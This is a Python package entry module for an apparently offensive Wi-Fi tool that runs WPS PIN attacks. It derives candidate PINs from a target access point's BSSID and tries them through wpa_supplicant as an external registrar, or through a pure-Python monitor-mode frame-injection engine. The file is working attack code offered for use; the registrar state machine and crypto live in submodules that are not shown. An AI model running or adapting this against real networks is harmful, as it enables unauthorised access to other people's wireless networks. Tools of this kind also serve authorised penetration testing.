"""In-house WPS external-registrar PIN attack.

Public surface (import-compatible with the CLI command):

- ``generate_pin(bssid) -> list[str]`` — default/derived candidate PINs.
- ``validate_pin(pin) -> bool`` — 8-digit checksum validation.
- ``run_wps_attack(...) -> WPSAttackResult`` — build transport + attack and run.
- ``WPSAttackResult`` — outcome dataclass.

Internals live in submodules: :mod:`crypto` (DH/KDF/keys), :mod:`_aes`
(vendored AES), :mod:`messages` (WSC codec), :mod:`keyspace` (PIN space),
:mod:`attack` (registrar state machine), :mod:`transport` (live EAPOL —
experimental, hardware-verified).
"""

from __future__ import annotations

from collections.abc import Callable

from .attack import RegistrarAttack, WPSAttackResult
from .keyspace import default_pins, validate_pin
from .transport import LiveTransport

__all__ = [
    "WPSAttackResult",
    "generate_pin",
    "run_wps_attack",
    "validate_pin",
]


def generate_pin(bssid: str) -> list[str]:
    """Default/derived candidate WPS PINs for *bssid* (checksum-valid)."""
    return default_pins(bssid)


def run_wps_attack(
    bssid: str,
    src_mac: bytes | str,
    iface: str,
    pins: list[str] | None = None,
    duration: float = 60.0,
    on_progress: Callable[[str], None] | None = None,
    engine: str = "supplicant",
    delay: float = 1.0,
) -> WPSAttackResult:
    """Run a WPS PIN attack against *bssid* on *iface*.

    - ``engine="supplicant"`` (default) drives the OS ``wpa_supplicant`` as an
      external registrar (``WPS_REG``). It performs association, EAP and the
      WSC crypto itself — verified working on NetHunter (ath9k_htc).
    - ``engine="inhouse"`` uses the pure-Python monitor-mode transport and
      registrar state machine. The crypto core is tested, but on-air frame
      injection is driver-dependent and unverified on many adapters.
    """
    if engine == "supplicant":
        from .supplicant import Supplicant, SupplicantAttack

        with Supplicant(iface=iface) as sup:
            sup_attack = SupplicantAttack(bssid=bssid, supplicant=sup)
            return sup_attack.run(
                pins=pins, duration=duration, on_progress=on_progress, delay=delay
            )

    if isinstance(src_mac, str):
        src_mac = bytes.fromhex(src_mac.replace(":", ""))
    bssid_bytes = bytes.fromhex(bssid.replace(":", "").lower())
    transport = LiveTransport(iface=iface, bssid=bssid_bytes, src_mac=src_mac)
    attack = RegistrarAttack(bssid=bssid, src_mac=src_mac, transport=transport)
    return attack.run(pins=pins, duration=duration, on_progress=on_progress, delay=delay)
